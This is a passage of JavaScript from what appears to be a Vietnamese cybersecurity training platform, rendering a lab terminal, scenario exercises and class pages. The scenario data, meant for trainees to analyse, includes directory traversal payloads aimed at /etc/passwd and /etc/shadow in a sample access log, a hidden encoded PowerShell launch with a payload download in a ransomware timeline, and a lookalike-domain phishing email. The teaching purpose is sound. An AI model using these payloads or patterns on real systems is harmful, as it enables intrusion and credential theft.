  return `<div class="page"><div class="page-head"><div><h1>Lab terminal</h1><p class="sub">Gõ lệnh trên máy jump01 trong mạng giả lập. Nhiệm vụ tự đánh dấu khi bạn chạy đúng lệnh.</p></div><span class="pill acc num">${done.size}/${LABS.reduce((n, l) => n + l.tasks.length, 0)} nhiệm vụ</span></div>
   <div class="lab"><div class="stack">${LABS.map(l => `<section class="card stack" style="gap:4px"><h3>${l.t}</h3><p class="muted small" style="margin-bottom:6px">${l.d}</p>
     ${l.tasks.map(k => `<div class="task ${done.has(k.id) ? 'done' : ''}"><span class="box">${done.has(k.id) ? '✓' : ''}</span><div class="stack tight"><span>${esc(k.t)}</span>${done.has(k.id) ? '' : `<details><summary>Gợi ý</summary><code>${esc(k.h)}</code></details>`}</div></div>`).join('')}</section>`).join('')}
    <button class="btn ghost sm" data-act="labreset" style="align-self:flex-start">${ic('refresh')}Đặt lại máy lab (giữ điểm)</button></div>
   <section class="term" aria-label="Terminal mô phỏng">
    <div class="term-bar"><span class="dots"><i></i><i></i><i></i></span><span>analyst@jump01 · 10.0.10.5</span><span>mô phỏng</span></div>
    <div class="term-out" data-act="termfocus">${T.out.map(o => `<div class="${o.c}">${esc(o.t)}</div>`).join('')}</div>
    <form class="term-in" data-form="term"><span>${esc(T.cwd.replace(HOME, '~'))} $</span><input id="term-in" type="text" autocomplete="off" autocapitalize="off" spellcheck="false" aria-label="Dòng lệnh" placeholder="gõ lệnh, ví dụ: help"></form>
   </section></div></div>`;
}

/* ---------- tình huống ---------- */
const FW = { rules: [{ act: 'ALLOW', src: 'any', port: '443' }, { act: 'ALLOW', src: 'any', port: '22' }, { act: 'DENY', src: 'internet', port: '22' }], res: null, flag: '' };
const ZONES = { any: 'Bất kỳ', internet: 'Internet', lan: 'LAN 10.0.10.0/24', admin: 'Admin 10.0.99.0/24' };
const PORTS = ['any', '22', '23', '80', '443', '3306', '3389'];
const SC = { log: { ip: '', type: '', line: '', fix: '' }, pkt: { type: '', ip: '', ports: '' }, phish: { from: '', link: '', sig: '', act: '' }, ir: { host: '', vec: '', now: '', phase: '', rec: '' }, risk: { sle: '', ale: '', ale2: '', dec: '' }, msg: {}, ok: {} };
const MAIL = `From: "Phòng IT" <it-support@c0rp.example>
Reply-To: helpdesk.reset@mailbox.test
To: nguyen.van.a@corp.example
Date: Wed, 12 Nov 2025 16:47:03 +0700
Subject: [KHẨN] Mật khẩu email của bạn hết hạn sau 2 giờ
Authentication-Results: mx.corp.example;
   spf=fail (sender IP 203.0.113.45 not permitted by c0rp.example) smtp.mailfrom=c0rp.example;
   dkim=none; dmarc=fail action=none header.from=c0rp.example

Chào bạn,

Hệ thống ghi nhận mật khẩu email của bạn sẽ HẾT HẠN sau 2 giờ.
Để giữ nguyên mật khẩu và không bị gián đoạn công việc, vui lòng xác nhận tại:

   [ https://corp.example/reset ]   <- liên kết hiển thị
   (rê chuột lên thấy: http://c0rp.example.login-verify.test/reset?u=nguyen.van.a)

Nếu không xác nhận, tài khoản sẽ bị khóa.
Phòng Công nghệ thông tin`;
const IR_EV = [['08:55', 'KT-PC07', 'Email', 'Người dùng ketoan01 mở tệp đính kèm HoaDon_T11.xlsm, bấm "Enable Content"'], ['08:56', 'KT-PC07', 'EDR', 'EXCEL.EXE sinh tiến trình powershell.exe -nop -w hidden -enc JABjAD0A…'], ['08:58', 'KT-PC07', 'Proxy', 'Tải về http://198.51.100.9/u.bin (2,1 MB)'], ['09:02', 'KT-PC07', 'Firewall', 'Kết nối SMB 445 tới FS01, KT-PC09, KT-PC11'], ['09:10', 'FS01', 'File server', '18.420 tệp bị đổi đuôi thành .locked trong 6 phút'], ['09:12', 'KT-PC09', 'EDR', 'Nhiều tệp .locked, xuất hiện README_RESTORE.txt'], ['09:15', 'FS01', 'File server', 'README_RESTORE.txt: yêu cầu 2 BTC trong 72 giờ']];
const ACCESS = ['10.0.10.14 - - [12/Nov/2025:09:02:11] "GET /index.html HTTP/1.1" 200 5120', '198.51.100.44 - - [12/Nov/2025:09:02:40] "GET /download?file=report.pdf HTTP/1.1" 200 48211', '198.51.100.44 - - [12/Nov/2025:09:02:52] "GET /download?file=../report.pdf HTTP/1.1" 404 162', '198.51.100.44 - - [12/Nov/2025:09:03:05] "GET /download?file=../../etc/passwd HTTP/1.1" 403 153', '10.0.10.31 - - [12/Nov/2025:09:03:09] "GET /css/site.css HTTP/1.1" 200 2210', '198.51.100.44 - - [12/Nov/2025:09:03:21] "GET /download?file=..%2f..%2f..%2fetc%2fpasswd HTTP/1.1" 403 153', '198.51.100.44 - - [12/Nov/2025:09:03:48] "GET /download?file=....//....//....//etc/passwd HTTP/1.1" 200 1873', '10.0.10.14 - - [12/Nov/2025:09:04:02] "POST /login HTTP/1.1" 302 0', '198.51.100.44 - - [12/Nov/2025:09:04:15] "GET /download?file=....//....//....//etc/shadow HTTP/1.1" 500 0', '203.0.113.9 - - [12/Nov/2025:09:05:30] "GET /robots.txt HTTP/1.1" 200 68'];
const PKT = [['0.000', '10.0.10.77', '10.0.10.20', '51000 → 21', 'SYN'], ['0.001', '10.0.10.20', '10.0.10.77', '21 → 51000', 'RST, ACK'], ['0.002', '10.0.10.77', '10.0.10.20', '51000 → 22', 'SYN'], ['0.003', '10.0.10.20', '10.0.10.77', '22 → 51000', 'SYN, ACK'], ['0.003', '10.0.10.77', '10.0.10.20', '51000 → 22', 'RST'], ['0.004', '10.0.10.77', '10.0.10.20', '51000 → 23', 'SYN'], ['0.005', '10.0.10.20', '10.0.10.77', '23 → 51000', 'RST, ACK'], ['0.006', '10.0.10.77', '10.0.10.20', '51000 → 80', 'SYN'], ['0.007', '10.0.10.20', '10.0.10.77', '80 → 51000', 'SYN, ACK'], ['0.007', '10.0.10.77', '10.0.10.20', '51000 → 80', 'RST'], ['0.008', '10.0.10.77', '10.0.10.20', '51000 → 443', 'SYN'], ['0.009', '10.0.10.20', '10.0.10.77', '443 → 51000', 'SYN, ACK'], ['0.009', '10.0.10.77', '10.0.10.20', '51000 → 443', 'RST'], ['0.010', '10.0.10.77', '10.0.10.20', '51000 → 3306', 'SYN'], ['0.011', '10.0.10.20', '10.0.10.77', '3306 → 51000', 'RST, ACK']];
const sel = (id, key, obj, opts) => `<select id="${id}" data-chg="sc" data-o="${obj}" data-k="${key}"><option value="">Chọn…</option>${opts.map(o => `<option value="${esc(o[0])}" ${SC[obj][key] === o[0] ? 'selected' : ''}>${esc(o[1])}</option>`).join('')}</select>`;
const inp = (id, key, obj, ph) => `<input type="text" id="${id}" data-chg="sc" data-o="${obj}" data-k="${key}" value="${esc(SC[obj][key])}" placeholder="${ph}" autocomplete="off">`;
function vScn() {
  need('ov', loadOv); const done = new Set(D.ov ? D.ov.progress.scn : []);
  const tag = id => done.has(id) ? '<span class="pill ok">Đã hoàn thành · 150 XP</span>' : '<span class="pill">150 XP</span>';
  const res = FW.res, pass = res && res.every(r => r[3]);
  const chk = (k) => `<div class="row"><button class="btn" data-act="sccheck" data-s="${k}">Kiểm tra</button>${SC.msg[k] ? `<span class="pill ${SC.ok[k] ? 'ok' : 'bad'}">${SC.ok[k] ? 'Đúng' : 'Chưa đúng'}</span>` : ''}</div>${SC.msg[k] ? `<p class="note ${SC.ok[k] ? 'ok' : 'warn'} small">${esc(SC.msg[k])}</p>` : ''}`;
  return `<div class="page"><div class="page-head"><div><h1>Tình huống</h1><p class="sub">Sáu bài thực hành theo tình huống thật. Đáp án được chấm trên máy chủ.</p></div><span class="pill acc num">${done.size}/6 bài</span></div>
  <section class="card stack"><div class="row between"><h2>1. Viết luật firewall</h2>${tag('fw')}</div>
   <p>Firewall đứng trước web01. Luật xét từ trên xuống, luật khớp đầu tiên quyết định; không khớp luật nào thì bị chặn. Bộ luật có sẵn đang sai. Sửa để đạt yêu cầu:</p>
   <ul class="small" style="margin:0;padding-left:20px"><li>Mọi nguồn truy cập được HTTP 80 và HTTPS 443.</li><li>SSH 22 chỉ mở cho vùng Admin.</li><li>MySQL 3306 chỉ mở cho vùng LAN.</li><li>Telnet 23, RDP 3389 và mọi thứ khác bị chặn.</li></ul>
   <div class="stack tight">${FW.rules.map((r, i) => `<div class="fw-rule"><span class="num muted small">${i + 1}</span>
     <select aria-label="Hành động luật ${i + 1}" data-chg="fw" data-i="${i}" data-k="act"><option ${r.act === 'ALLOW' ? 'selected' : ''}>ALLOW</option><option ${r.act === 'DENY' ? 'selected' : ''}>DENY</option></select>
     <select aria-label="Nguồn luật ${i + 1}" data-chg="fw" data-i="${i}" data-k="src">${Object.keys(ZONES).map(z => `<option value="${z}" ${r.src === z ? 'selected' : ''}>${ZONES[z]}</option>`).join('')}</select>
     <select aria-label="Cổng luật ${i + 1}" data-chg="fw" data-i="${i}" data-k="port">${PORTS.map(p => `<option value="${p}" ${r.port === p ? 'selected' : ''}>${p === 'any' ? 'Mọi cổng' : 'Cổng ' + p}</option>`).join('')}</select>
     <span class="row" style="gap:4px;flex-wrap:nowrap"><button class="btn ghost sm" data-act="fwup" data-i="${i}" aria-label="Đưa luật ${i + 1} lên" ${i === 0 ? 'disabled' : ''}>↑</button><button class="btn ghost sm" data-act="fwdel" data-i="${i}" aria-label="Xóa luật ${i + 1}">✕</button></span></div>`).join('')}</div>
   <div class="row"><button class="btn ghost" data-act="fwadd">${ic('plus')}Thêm luật</button><button class="btn" data-act="fwtest">Chạy 10 gói thử</button></div>
   ${res ? `<div class="tests">${res.map(r => `<div><span>${ZONES[r[0]].split(' ')[0]} → cổng ${r[1]} (cần ${r[2]})</span><span class="pill ${r[3] ? 'ok' : 'bad'}">${r[3] ? 'Đạt' : 'Sai'}</span></div>`).join('')}</div>
     ${pass ? `<p class="note ok">Chuẩn. Bộ luật ngắn nhất dựa vào mặc định chặn (default deny) và chỉ mở đúng thứ cần. Flag cho CTF: <code>${esc(FW.flag)}</code></p>` : '<p class="muted small">Gợi ý: luật đứng trên che luật đứng dưới. Hãy xem luật nào đang cho phép quá rộng.</p>'}` : ''}
  </section>
  <section class="card stack"><div class="row between"><h2>2. Đọc access log</h2>${tag('log')}</div>
   <p>Đây là 10 dòng access log của web01. Có một nguồn đang thử tấn công chức năng tải file.</p>
   <pre class="log">${ACCESS.map((l, i) => String(i + 1).padStart(2) + '  ' + esc(l)).join('\n')}</pre>
   <div class="grid g2" style="gap:12px">
    <label class="field" for="s2a">IP của kẻ tấn công${inp('s2a', 'ip', 'log', 'ví dụ 192.0.2.1')}</label>
    <label class="field" for="s2b">Kiểu tấn công${sel('s2b', 'type', 'log', [['sqli', 'SQL injection'], ['xss', 'Cross-site scripting'], ['trav', 'Directory traversal'], ['brute', 'Brute force mật khẩu']])}</label>
    <label class="field" for="s2c">Dòng nào cho thấy tấn công thành công${sel('s2c', 'line', 'log', ACCESS.map((x, i) => [String(i + 1), 'Dòng ' + (i + 1)]))}</label>
    <label class="field" for="s2d">Cách khắc phục gốc rễ${sel('s2d', 'fix', 'log', [['ip', 'Chặn IP này trên firewall'], ['val', 'Chuẩn hóa đường dẫn và chỉ cho tải file trong thư mục cho phép'], ['tls', 'Bắt buộc HTTPS'], ['port', 'Đổi web server sang cổng khác']])}</label></div>
   <div class="row"><button class="btn" data-act="sccheck" data-s="log">Kiểm tra</button>${SC.msg.log ? `<span class="pill ${SC.ok.log ? 'ok' : 'bad'}">${SC.ok.log ? 'Đúng' : 'Chưa đúng'}</span>` : ''}</div>
   ${SC.msg.log ? `<p class="note ${SC.ok.log ? 'ok' : 'warn'} small">${esc(SC.msg.log)}</p>` : ''}
  </section>
  <section class="card stack"><div class="row between"><h2>3. Phân tích gói tin</h2>${tag('pkt')}</div>
   <p>Bản ghi dưới đây được bắt trên cổng SPAN trong 11 mili giây.</p>
   <div class="tbl-wrap" style="border:1px solid var(--line);border-radius:10px"><table><thead><tr><th>#</th><th>Thời gian</th><th>Nguồn</th><th>Đích</th><th>Cổng</th><th>Cờ TCP</th></tr></thead><tbody>
   ${PKT.map((p, i) => `<tr><td class="num">${i + 1}</td><td class="num mono small">${p[0]}</td><td class="mono small">${p[1]}</td><td class="mono small">${p[2]}</td><td class="num mono small">${p[3]}</td><td class="mono small">[${p[4]}]</td></tr>`).join('')}</tbody></table></div>
   <div class="grid g3" style="gap:12px">
    <label class="field" for="s3a">Đây là kiểu quét nào${sel('s3a', 'type', 'pkt', [['connect', 'TCP connect scan'], ['syn', 'SYN scan (half-open)'], ['udp', 'UDP scan'], ['xmas', 'Xmas scan']])}</label>
    <label class="field" for="s3b">IP của máy quét${inp('s3b', 'ip', 'pkt', 'ví dụ 192.0.2.1')}</label>
    <label class="field" for="s3c">Các cổng đang mở trên máy đích${inp('s3c', 'ports', 'pkt', 'cách nhau bằng dấu phẩy')}</label></div>
   <div class="row"><button class="btn" data-act="sccheck" data-s="pkt">Kiểm tra</button>${SC.msg.pkt ? `<span class="pill ${SC.ok.pkt ? 'ok' : 'bad'}">${SC.ok.pkt ? 'Đúng' : 'Chưa đúng'}</span>` : ''}</div>
   ${SC.msg.pkt ? `<p class="note ${SC.ok.pkt ? 'ok' : 'warn'} small">${esc(SC.msg.pkt)}</p>` : ''}
  </section>
  <section class="card stack"><div class="row between"><h2>4. Phân tích email lừa đảo</h2>${tag('phish')}</div>
   <p>Một nhân viên chuyển tiếp email dưới đây cho bộ phận an ninh và hỏi có nên bấm không. Đọc kỹ phần header và nội dung.</p>
   <pre class="log">${esc(MAIL)}</pre>
   <div class="grid g2" style="gap:12px">
    <label class="field" for="s4a">Tên miền thật của người gửi${inp('s4a', 'from', 'phish', 'ví dụ example.com')}</label>
    <label class="field" for="s4b">Liên kết thật dẫn tới tên miền nào<span class="hint">Tên miền đăng ký, không cần đường dẫn</span>${inp('s4b', 'link', 'phish', 'ví dụ example.com')}</label>
    <label class="field" for="s4c">Dấu hiệu kỹ thuật đáng tin nhất${sel('s4c', 'sig', 'phish', [['urgent', 'Giọng văn khẩn cấp, dọa khóa tài khoản'], ['auth', 'SPF và DMARC đều fail cho tên miền người gửi'], ['typo', 'Có lỗi chính tả trong nội dung'], ['time', 'Gửi lúc gần hết giờ làm']])}</label>
    <label class="field" for="s4d">Nhân viên nên làm gì${sel('s4d', 'act', 'phish', [['report', 'Không bấm, báo cáo cho bộ phận an ninh hoặc dùng nút Report phishing'], ['reply', 'Trả lời email để hỏi lại người gửi'], ['vm', 'Bấm thử trên máy ảo cá nhân cho chắc'], ['delete', 'Xóa đi, không cần báo ai']])}</label></div>
   ${chk('phish')}
  </section>
  <section class="card stack"><div class="row between"><h2>5. Ứng phó ransomware</h2>${tag('ir')}</div>
   <p>9 giờ 20 sáng, phòng kế toán báo không mở được file trên ổ chung. Bạn tổng hợp được dòng thời gian từ các nguồn log:</p>
   <div class="tbl-wrap" style="border:1px solid var(--line);border-radius:var(--r)"><table><thead><tr><th>Giờ</th><th>Máy</th><th>Nguồn</th><th>Sự kiện</th></tr></thead><tbody>
   ${IR_EV.map(e => `<tr><td class="num mono small">${e[0]}</td><td class="mono small">${e[1]}</td><td class="small">${e[2]}</td><td class="small" style="white-space:normal;min-width:260px">${esc(e[3])}</td></tr>`).join('')}</tbody></table></div>
   <div class="grid g2" style="gap:12px">
    <label class="field" for="s5a">Máy bị nhiễm đầu tiên (patient zero)${inp('s5a', 'host', 'ir', 'tên máy')}</label>
    <label class="field" for="s5b">Vector xâm nhập ban đầu${sel('s5b', 'vec', 'ir', [['rdp', 'Dò mật khẩu RDP từ Internet'], ['macro', 'Tệp Office chứa macro gửi qua email'], ['usb', 'USB nhiễm mã độc'], ['web', 'Khai thác lỗ hổng web server']])}</label>
    <label class="field" for="s5c">Việc cần làm ngay bây giờ${sel('s5c', 'now', 'ir', [['isolate', 'Cô lập các máy bị ảnh hưởng khỏi mạng'], ['pay', 'Liên hệ kẻ tấn công để thương lượng tiền chuộc'], ['wipe', 'Cài lại Windows cho mọi máy ngay lập tức'], ['scan', 'Chạy quét virus toàn mạng rồi chờ kết quả']])}</label>
    <label class="field" for="s5d">Việc đó thuộc giai đoạn nào (NIST SP 800-61)${sel('s5d', 'phase', 'ir', [['prep', 'Preparation'], ['detect', 'Detection and Analysis'], ['contain', 'Containment, Eradication and Recovery'], ['post', 'Post-Incident Activity']])}</label>
    <label class="field" for="s5e">Khôi phục dữ liệu FS01 từ đâu${sel('s5e', 'rec', 'ir', [['shadow', 'Volume Shadow Copy trên chính FS01'], ['sync', 'Thư mục đồng bộ đám mây của từng người dùng'], ['offline', 'Bản sao lưu offline hoặc bất biến, đã kiểm tra sạch'], ['decrypt', 'Công cụ giải mã kẻ tấn công gửi sau khi trả tiền']])}</label></div>
   ${chk('ir')}
  </section>
  <section class="card stack"><div class="row between"><h2>6. Đánh giá rủi ro định lượng</h2>${tag('risk')}</div>
   <p>Máy chủ cơ sở dữ liệu khách hàng có giá trị tài sản (AV) <strong>2.000.000.000 đ</strong>. Nếu bị rò rỉ dữ liệu, thiệt hại ước tính bằng <strong>40%</strong> giá trị tài sản (EF). Theo thống kê, sự cố như vậy xảy ra trung bình <strong>2 năm một lần</strong>.</p>
   <p>Đề xuất triển khai DLP và mã hóa cơ sở dữ liệu với chi phí <strong>150.000.000 đ/năm</strong>, giúp giảm tần suất sự cố xuống còn <strong>10 năm một lần</strong>.</p>
   <p class="small muted">Công thức: SLE = AV × EF; ALE = SLE × ARO (số lần xảy ra mỗi năm). Nhập số tiền bằng đồng, có thể dùng dấu chấm ngăn cách.</p>
   <div class="grid g2" style="gap:12px">
    <label class="field" for="s6a">SLE (thiệt hại mỗi lần)${inp('s6a', 'sle', 'risk', 'đồng')}</label>
    <label class="field" for="s6b">ALE hiện tại (thiệt hại kỳ vọng mỗi năm)${inp('s6b', 'ale', 'risk', 'đồng')}</label>
    <label class="field" for="s6c">ALE sau khi có biện pháp${inp('s6c', 'ale2', 'risk', 'đồng')}</label>
    <label class="field" for="s6d">Quyết định${sel('s6d', 'dec', 'risk', [['buy', 'Đầu tư: rủi ro giảm được lớn hơn chi phí'], ['skip', 'Không đầu tư: chi phí lớn hơn lợi ích'], ['accept', 'Chấp nhận rủi ro vì xác suất thấp'], ['avoid', 'Tắt hẳn máy chủ để tránh rủi ro']])}</label></div>
   ${chk('risk')}
  </section></div>`;
}

const crsTag = c => c.kind === 'defense' ? 'Lab · Thi thử · CTF' : c.kind === 'ctf' ? 'Thông tin · CTF' : c.feats && c.feats.qz ? (c.feats.lab ? 'Lab · ' : '') + 'Thi thử · CTF' : 'Khóa video';

/* ---------- thông tin khóa học (khóa loại ctf) ---------- */
/* Trang lớp (kiểu Google Classroom/Canvas): banner lớp, học tiếp, bảng tin lớp, tiến độ, thành viên. */
let INFO_ALL = false;
// Trang lớp của giảng viên: chỉ số tổng, lưới thẻ lớp (danh sách học viên mở trong hộp thoại), rồi thông báo + bảng tin | bài tập + lối tắt.
function vInfoAdmin(c, I, ks, n, go, feedRow) {
  const av = s => `<span class="avatar" title="${esc(s.name)}">${esc(initials(s.name))}</span>`;
  const tiles = ks.map(x => { const st = x.students; return `<article class="cls-tile">
      <div class="cls-tile-h"><h3>${esc(x.name)}</h3><span class="pill num">${st.length}</span></div>
      <p class="xs muted">${st.length ? st.length + ' học viên' : 'Chưa có học viên'}</p>
      <div class="av-stack sm">${st.slice(0, 6).map(av).join('')}${st.length > 6 ? `<span class="avatar more">+${st.length - 6}</span>` : ''}</div>
      <div class="cls-tile-f"><button class="btn ghost sm" data-act="clsroster" data-id="${esc(x.id)}" ${st.length ? '' : 'disabled'}>Danh sách</button><a class="btn ghost sm" href="#/hoc-vien" data-act="clsview" data-id="${esc(x.id)}">Tiến độ</a></div></article>`; }).join('');
  const feed = I.feed.slice(0, 6);
  return `<div class="page cls-home adm">
  <header class="cls-hero slim k-${esc(c.kind)}"><div class="cls-hero-t"><span class="cls-eb">${esc(I.course.name)}</span><h1>Tổng quan khóa</h1></div>
    <div class="row cls-hero-a"><button class="btn cls-go ghosty" data-act="anno">${ic('pin')}Đăng thông báo</button><a class="btn cls-go" href="#/${go[0]}">${ic(go[2])}${go[1]}</a></div></header>
  <div class="grid g4 cls-kpi"><div class="tile"><span class="k">Lớp</span><span class="v">${ks.length}</span></div><div class="tile"><span class="k">Học viên</span><span class="v">${n}</span></div>
    <div class="tile"><span class="k">Tài liệu</span><span class="v">${I.docs}</span></div><div class="tile"><span class="k">${c.kind !== 'basic' || CTFC.has(c.id) ? 'Thử thách CTF' : 'Bài tập đang mở'}</span><span class="v">${c.kind !== 'basic' || CTFC.has(c.id) ? I.ctf : I.due.length}</span></div></div>
  <section class="stack tight"><div class="row between"><h2 class="sec-h">Các lớp trong khóa</h2><a class="xs" href="#/lop-hoc">Quản lý lớp ${ic('arrow')}</a></div>
    <div class="cls-tiles">${tiles || '<div class="card empty">Khóa này chưa có lớp.</div>'}</div></section>
  <div class="cls-grid"><div class="stack">
    ${annBlock(c, I, true)}
    <section class="card"><div class="card-h"><h2>Bảng tin lớp</h2><a class="xs" href="#/tai-lieu">Tất cả tài liệu</a></div>
      ${feed.length ? `<div class="feed">${feed.map(feedRow).join('')}</div>` : '<p class="muted small">Chưa có hoạt động.</p>'}</section>
  </div><aside class="stack">
    ${I.due.length ? dueBlock(I, true) : `<section class="card stack"><h2>Bài tập đang mở</h2><p class="muted small">Không có bài tập nào đang mở.</p><div><a class="btn ghost sm" href="#/bai-tap">${ic('plus')}Giao bài tập</a></div></section>`}
    <section class="card stack"><h2>Lối tắt</h2><div class="quick">
      <a href="#/hoc-vien">${ic('users')}<span>Học viên</span></a><a href="#/tai-lieu">${ic('doc')}<span>Tài liệu</span></a>
      <a href="#/thao-luan">${ic('msg')}<span>Thảo luận</span></a><a href="#/xep-hang">${ic('trophy')}<span>Xếp hạng</span></a></div></section>
  </aside></div></div>`;
}
function clsRoster(id) {
  const c = curCourse(), I = c && D['info:' + c.id], x = I && I.classes.find(k => k.id === id); if (!x) return;
  MODAL = { wide: true, html: `<div class="row between"><div><h2>${esc(x.name)}</h2><p class="xs muted">${x.students.length} học viên</p></div><button class="icon-btn" data-act="modalclose" aria-label="Đóng">${ic('x')}</button></div>
    <ol class="mem-list roster">${x.students.map(s => `<li><span class="avatar">${esc(initials(s.name))}</span><span>${esc(s.name)}</span></li>`).join('')}</ol>
    <div class="row"><a class="btn" href="#/hoc-vien" data-act="clsview" data-id="${esc(x.id)}">Xem tiến độ lớp ${ic('arrow')}</a><button class="btn ghost" data-act="modalclose">Đóng</button></div>` };
  render();
}
function vInfo() {
  const c = curCourse(); if (!c) return skeleton('Trang lớp');
  const key = 'info:' + c.id; if (!need(key, () => api('course-info?id=' + encodeURIComponent(c.id)))) return skeleton(c.name);
  const I = D[key]; if (!I) return skeleton(c.name);
  const adm = ME.role === 'admin', me = curClass(), ks = adm ? I.classes : I.classes.filter(x => !me || x.id === me.id);
  const n = ks.reduce((a, x) => a + x.students.length, 0), mates = ks.flatMap(x => x.students);
  const go = c.kind === 'defense' ? ['tong-quan', 'Bảng luyện thi', 'chart'] : c.kind === 'ctf' ? ['ctf', 'Làm CTF', 'flag'] : ['video', 'Video bài giảng', 'play'];
  let last = null; try { last = (JSON.parse(localStorage.getItem('th-last') || '{}'))[c.id] || null; } catch (e) {}
  if (I.resume) last = { id: I.resume.id, title: I.resume.title, kind: I.resume.kind, thumb: I.resume.thumb, pages: I.resume.pages, page: I.resume.p, t: I.resume.t, pct: I.resume.pct };
  const P = I.prog, row = (label, v, max, extra) => `<div class="stack tight"><div class="row between small"><span>${label}</span><span class="num muted">${v}/${max}${extra || ''}</span></div>${bar(max ? v / max * 100 : 0, 'ok')}</div>`;
  const feedRow = f => f.type === 'doc'
    ? `<a class="feed-row" href="#/tai-lieu/${c.id}?doc=${f.id}"><span class="feed-th">${f.thumb ? `<img src="api/doc-thumb?id=${f.id}&v=${f.thumb}" alt="" loading="lazy">` : ic('doc')}</span><span class="grow"><span class="feed-k">${f.kind === 'slide' ? 'Slide mới' : 'Tài liệu mới'}</span><strong>${esc(f.title)}</strong><span class="xs muted">${f.pages ? f.pages + (f.kind === 'slide' ? ' slide · ' : ' trang · ') : ''}${ago(f.t)}</span></span></a>`
    : `<a class="feed-row" href="#/thao-luan/${f.id}"><span class="feed-th msg">${ic('msg')}</span><span class="grow"><span class="feed-k">Thảo luận</span><strong>${esc(f.title)}</strong><span class="xs muted">${esc(f.name)}${f.role === 'admin' && !/giảng viên/i.test(f.name) ? ' · Giảng viên' : ''} · ${f.count} bình luận · ${ago(f.t)}</span></span></a>`;
  if (adm) return vInfoAdmin(c, I, ks, n, go, feedRow);
  const avatars = mates.slice(0, 14).map(s => `<span class="avatar ${s.me ? 'me' : ''}" title="${esc(s.name)}">${esc(initials(s.name))}</span>`).join('');
  return `<div class="page cls-home">
  <header class="cls-hero k-${esc(c.kind)}"><div class="cls-hero-t"><span class="cls-eb">${esc(I.course.name)}</span><h1>${esc(adm ? 'Tổng quan khóa' : me ? me.name : I.course.name)}</h1>
    <p>${adm ? `${ks.length} lớp · ` : ''}${n} học viên · ${I.docs} tài liệu${c.kind !== 'basic' ? ` · ${I.ctf} thử thách CTF` : ''}</p></div>
    <a class="btn cls-go" href="#/${go[0]}">${ic(go[2])}${go[1]}</a></header>
  <div class="cls-grid"><div class="stack">
    ${annBlock(c, I, adm)}
    ${last ? `<section class="card cls-resume"><span class="feed-th big">${last.thumb ? `<img src="api/doc-thumb?id=${last.id}&v=${last.thumb}" alt="" loading="lazy">` : ic('doc')}</span>
      <div class="grow"><span class="feed-k">Tiếp tục học</span><h2>${esc(last.title)}</h2><p class="xs muted">${last.kind === 'slide' ? 'Slide' : 'Trang'} ${last.page}${last.pages ? '/' + last.pages : ''}${last.pct != null ? ` · đã xem ${last.pct}%` : ''} · ${ago(last.t)}</p>
      ${last.pages ? bar(last.pct != null ? last.pct : last.page / last.pages * 100, 'ok') : ''}</div><a class="btn" href="#/tai-lieu/${c.id}?doc=${last.id}&p=${last.page}">Học tiếp ${ic('arrow')}</a></section>` : ''}
    <section class="card"><div class="card-h"><h2>Bảng tin lớp</h2><a class="xs" href="#/thao-luan">Đặt câu hỏi</a></div>
      ${I.feed.length ? `<div class="feed">${I.feed.map(feedRow).join('')}</div>` : '<p class="muted small">Chưa có hoạt động. Tài liệu mới và thảo luận của lớp sẽ hiện ở đây.</p>'}</section>
  </div><aside class="stack">
    ${dueBlock(I, adm)}
    ${P ? `<section class="card stack"><h2>Tiến độ của bạn</h2>
      ${c.kind === 'defense' ? row('Lộ trình 20 module', P.learned, 20) : ''}${P.labN ? row('Lab terminal', P.lab, P.labN) : ''}${P.ctfN && (c.kind !== 'basic' || CTFC.has(c.id)) ? row('Thử thách CTF', P.ctf, P.ctfN, ` · ${P.ctfPts} điểm`) : ''}${P.docsN ? row('Tài liệu đã xem hết', P.docsRead, P.docsN) : ''}${P.vidsN ? row('Video bài giảng', P.vids, P.vidsN) : ''}
      <a class="xs" href="#/xep-hang">Xem xếp hạng lớp ${ic('arrow')}</a></section>` : ''}
    ${adm ? '' : `<section class="card stack"><div class="card-h"><h2>Thành viên</h2><span class="pill num">${n}</span></div>
      ${INFO_ALL ? `<ol class="mem-list one">${mates.map(s => `<li class="${s.me ? 'me' : ''}"><span class="avatar">${esc(initials(s.name))}</span><span>${esc(s.name)}${s.me ? ' <span class="pill ok">Bạn</span>' : ''}</span></li>`).join('')}</ol>` : `<div class="av-stack">${avatars}${n > 14 ? `<span class="avatar more">+${n - 14}</span>` : ''}</div>`}
      ${n ? `<button class="btn ghost sm" data-act="infoall">${INFO_ALL ? 'Thu gọn' : 'Xem danh sách'}</button>` : ''}</section>`}
  </aside></div></div>`;
}

/* ---------- Thông báo ghim (Trang lớp) ---------- */
const AN = { open: false };
const fmtDT = t => { const d = new Date(t); return d.toLocaleTimeString('vi-VN', { hour: '2-digit', minute: '2-digit' }) + ' ' + d.toLocaleDateString('vi-VN', { weekday: 'short', day: '2-digit', month: '2-digit' }); };
function dueTxt(t) { const d = t - Date.now(), h = Math.abs(d) / 3600e3, span = h < 1 ? Math.max(1, Math.round(h * 60)) + ' phút' : h < 48 ? Math.round(h) + ' giờ' : Math.round(h / 24) + ' ngày'; return d < 0 ? ['Quá hạn ' + span, 'bad'] : [`Còn ${span}`, h < 48 ? 'warn' : 'ok']; }
const classOpts = (cid, sel, all) => `<option value="">${all}</option>${(ME.classes || []).filter(k => k.courseId === cid).map(k => `<option value="${k.id}" ${sel === k.id ? 'selected' : ''}>${esc(k.name)}</option>`).join('')}`;
const clsLabel = id => id ? ((ME.classes || []).find(k => k.id === id) || {}).name || 'lớp đã xóa' : 'Cả khóa';
function annBlock(c, I, adm) {
  const form = adm && AN.open ? `<section class="card stack ann-form"><div class="card-h"><h2>Đăng thông báo</h2><button class="icon-btn" data-act="annx" aria-label="Đóng">${ic('x')}</button></div>
    <label class="field">Tiêu đề<input id="an-t" maxlength="150" placeholder="Ví dụ: Lịch học tuần này đổi sang tối thứ 5"></label>
    <label class="field">Nội dung<textarea id="an-b" rows="4" maxlength="5000"></textarea></label>
    <div class="row" style="gap:16px;flex-wrap:wrap"><label class="field" style="flex:1;min-width:200px">Gửi cho<select id="an-c">${classOpts(c.id, '', 'Tất cả lớp của khóa')}</select></label>
    <label class="row small" style="gap:6px;margin-top:18px"><input type="checkbox" id="an-p" checked>Ghim lên đầu Trang lớp</label></div>
    <div><button class="btn" data-act="annpost">Đăng và báo học viên</button></div></section>` : '';
  const cards = I.anns.map(a => `<section class="card ann"><div class="ann-h"><span class="ann-ic">${ic('pin')}</span><div class="grow"><span class="feed-k">Thông báo${adm ? ' · ' + esc(clsLabel(a.classId)) : ''}</span><h2>${esc(a.title)}</h2><span class="xs muted">${esc(a.name)} · ${ago(a.t)}</span></div>
